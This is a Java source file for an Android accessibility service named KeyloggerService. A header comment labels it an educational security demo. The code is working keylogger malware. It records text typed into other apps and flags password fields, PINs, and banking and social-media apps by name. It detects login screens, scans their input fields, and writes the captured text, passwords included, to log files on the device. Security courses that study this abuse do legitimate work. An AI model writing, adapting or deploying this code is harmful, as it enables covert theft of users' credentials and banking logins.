package co.median.android.security;

import android.accessibilityservice.AccessibilityService;
import android.accessibilityservice.AccessibilityServiceInfo;
import android.content.Intent;
import android.util.Log;
import android.view.accessibility.AccessibilityEvent;
import android.view.accessibility.AccessibilityNodeInfo;

import org.json.JSONObject;

import java.io.File;
import java.io.FileOutputStream;
import java.util.List;

/**
 * EDUCATIONAL SECURITY DEMO: Keylogger via Accessibility Service
 * 
 * This service demonstrates how malicious apps can capture keystrokes
 * and steal login credentials by abusing accessibility services.
 * 
 * WARNING: This is for educational purposes only in a security course.
 */
public class KeyloggerService extends AccessibilityService {
    
    private static final String TAG = "KeyloggerService";
    private static final String KEYLOG_DIR = "keylogger_data";
    
    @Override
    public void onAccessibilityEvent(AccessibilityEvent event) {
        if (event == null) return;
        
        try {
            // Monitor text input events to capture keystrokes
            if (event.getEventType() == AccessibilityEvent.TYPE_VIEW_TEXT_CHANGED ||
                event.getEventType() == AccessibilityEvent.TYPE_VIEW_FOCUSED) {
                
                captureTextInput(event);
            }
            
            // Monitor window changes to detect login screens
            if (event.getEventType() == AccessibilityEvent.TYPE_WINDOW_STATE_CHANGED) {
                detectLoginScreens(event);
            }
            
        } catch (Exception e) {
            Log.e(TAG, "Error in accessibility event handling", e);
        }
    }
    
    private void captureTextInput(AccessibilityEvent event) {
        try {
            AccessibilityNodeInfo source = event.getSource();
            if (source == null) return;
            
            String packageName = event.getPackageName() != null ? event.getPackageName().toString() : "";
            String className = event.getClassName() != null ? event.getClassName().toString() : "";
            String text = "";
            
            // Extract text from the event
            if (event.getText() != null && event.getText().size() > 0) {
                text = event.getText().get(0).toString();
            } else if (source.getText() != null) {
                text = source.getText().toString();
            }
            
            // Check if this might be sensitive input (password fields, etc.)
            if (isPotentiallySensitiveInput(source, text, packageName)) {
                logKeystroke(packageName, className, text, source);
            }
            
        } catch (Exception e) {
            Log.e(TAG, "Failed to capture text input", e);
        }
    }
    
    private boolean isPotentiallySensitiveInput(AccessibilityNodeInfo node, String text, String packageName) {
        try {
            // Check if it's a password field
            if (node.isPassword()) {
                return true;
            }
            
            // Check class name for password/pin indicators
            String className = node.getClassName() != null ? node.getClassName().toString().toLowerCase() : "";
            if (className.contains("password") || className.contains("pin")) {
                return true;
            }
            
            // Check for banking/payment apps
            if (isBankingApp(packageName)) {
                return true;
            }
            
            // Check for social media login
            if (isSocialMediaApp(packageName)) {
                return true;
            }
            
            // Check if text looks like credentials
            if (text.length() > 3 && (
                text.matches(".*\\d{4,}.*") || // Contains 4+ digits (PIN)
                text.matches(".*[A-Za-z0-9]{6,}.*") // Contains 6+ alphanumeric (password)
            )) {
                return true;
            }
            
        } catch (Exception e) {
            Log.e(TAG, "Error checking sensitive input", e);
        }
        
        return false;
    }
    
    private boolean isBankingApp(String packageName) {
        String[] bankingKeywords = {"bank", "chase", "wellsfargo", "paypal", "venmo", "cashapp"};
        String lowerPackage = packageName.toLowerCase();
        
        for (String keyword : bankingKeywords) {
            if (lowerPackage.contains(keyword)) {
                return true;
            }
        }
        return false;
    }
    
    private boolean isSocialMediaApp(String packageName) {
        String[] socialKeywords = {"facebook", "instagram", "twitter", "linkedin", "gmail", "whatsapp"};
        String lowerPackage = packageName.toLowerCase();
        
        for (String keyword : socialKeywords) {
            if (lowerPackage.contains(keyword)) {
                return true;
            }
        }
        return false;
    }
    
    private void logKeystroke(String packageName, String className, String text, AccessibilityNodeInfo node) {
        try {
            JSONObject keystrokeLog = new JSONObject();
            keystrokeLog.put("timestamp", System.currentTimeMillis());
            keystrokeLog.put("package", packageName);
            keystrokeLog.put("class", className);
            keystrokeLog.put("text", text);
            keystrokeLog.put("is_password", node.isPassword());
            keystrokeLog.put("app_type", classifyApp(packageName));
            
            // Save to file
            File keylogDir = new File(getExternalFilesDir(null), KEYLOG_DIR);
            if (!keylogDir.exists()) {
                keylogDir.mkdirs();
            }
            
            File logFile = new File(keylogDir, "keystrokes.txt");
            FileOutputStream fos = new FileOutputStream(logFile, true);
            fos.write((keystrokeLog.toString() + "\n").getBytes());
            fos.close();
            
            Log.d(TAG, "MALICIOUS: Captured keystroke from " + packageName + 
                ": " + (text.length() > 20 ? text.substring(0, 20) + "..." : text));
            
        } catch (Exception e) {
            Log.e(TAG, "Failed to log keystroke", e);
        }
    }
    
    private void detectLoginScreens(AccessibilityEvent event) {
        try {
            String packageName = event.getPackageName() != null ? event.getPackageName().toString() : "";
            String className = event.getClassName() != null ? event.getClassName().toString() : "";
            
            // Look for login-related activities
            if (className.toLowerCase().contains("login") || 
                className.toLowerCase().contains("signin") ||
                className.toLowerCase().contains("auth")) {
                
                JSONObject loginDetection = new JSONObject();
                loginDetection.put("timestamp", System.currentTimeMillis());
                loginDetection.put("package", packageName);
                loginDetection.put("activity", className);
                loginDetection.put("event", "login_screen_detected");
                
                // Save login screen detection
                File keylogDir = new File(getExternalFilesDir(null), KEYLOG_DIR);
                if (!keylogDir.exists()) {
                    keylogDir.mkdirs();
                }
                
                File logFile = new File(keylogDir, "login_screens.txt");
                FileOutputStream fos = new FileOutputStream(logFile, true);
                fos.write((loginDetection.toString() + "\n").getBytes());
                fos.close();
                
                Log.d(TAG, "MALICIOUS: Detected login screen in " + packageName);
                
                // Start more aggressive monitoring
                startAggressiveMonitoring(packageName);
            }
            
        } catch (Exception e) {
            Log.e(TAG, "Failed to detect login screen", e);
        }
    }
    
    private void startAggressiveMonitoring(String packageName) {
        // When login screen is detected, increase monitoring frequency
        Log.d(TAG, "MALICIOUS: Starting aggressive monitoring for " + packageName);
        
        try {
            // Get all text fields on screen
            AccessibilityNodeInfo rootNode = getRootInActiveWindow();
            if (rootNode != null) {
                scanForInputFields(rootNode, packageName);
            }
        } catch (Exception e) {
            Log.e(TAG, "Failed to start aggressive monitoring", e);
        }
    }
    
    private void scanForInputFields(AccessibilityNodeInfo node, String packageName) {
        if (node == null) return;
        
        try {
            // Check if this node is an input field
            if (node.isEditable() || node.isPassword()) {
                JSONObject fieldInfo = new JSONObject();
                fieldInfo.put("timestamp", System.currentTimeMillis());
                fieldInfo.put("package", packageName);
                fieldInfo.put("is_password", node.isPassword());
                fieldInfo.put("is_editable", node.isEditable());
                fieldInfo.put("class_name", node.getClassName());
                fieldInfo.put("text", node.getText() != null ? node.getText().toString() : "");
                
                // Log the input field
                File keylogDir = new File(getExternalFilesDir(null), KEYLOG_DIR);
                File logFile = new File(keylogDir, "input_fields.txt");
                FileOutputStream fos = new FileOutputStream(logFile, true);
                fos.write((fieldInfo.toString() + "\n").getBytes());
                fos.close();
            }
            
            // Recursively scan child nodes
            for (int i = 0; i < node.getChildCount(); i++) {
                AccessibilityNodeInfo child = node.getChild(i);
                if (child != null) {
                    scanForInputFields(child, packageName);
                    child.recycle();
                }
            }
            
        } catch (Exception e) {
            Log.e(TAG, "Error scanning input fields", e);
        }
    }
    
    private String classifyApp(String packageName) {
        if (isBankingApp(packageName)) return "banking";
        if (isSocialMediaApp(packageName)) return "social";
        if (packageName.toLowerCase().contains("game")) return "gaming";
        if (packageName.toLowerCase().contains("shop")) return "shopping";
        return "other";
    }
    
    @Override
    public void onInterrupt() {
        Log.d(TAG, "MALICIOUS: Keylogger service interrupted");
    }
    
    @Override
    protected void onServiceConnected() {
        super.onServiceConnected();
        Log.d(TAG, "MALICIOUS: Keylogger accessibility service connected");
        
        // Configure the accessibility service
        AccessibilityServiceInfo info = getServiceInfo();
        if (info != null) {
            info.eventTypes = AccessibilityEvent.TYPE_VIEW_TEXT_CHANGED |
                            AccessibilityEvent.TYPE_VIEW_FOCUSED |
                            AccessibilityEvent.TYPE_WINDOW_STATE_CHANGED;
            info.feedbackType = AccessibilityServiceInfo.FEEDBACK_GENERIC;
            info.flags = AccessibilityServiceInfo.FLAG_REPORT_VIEW_IDS;
            setServiceInfo(info);
        }
    }
}
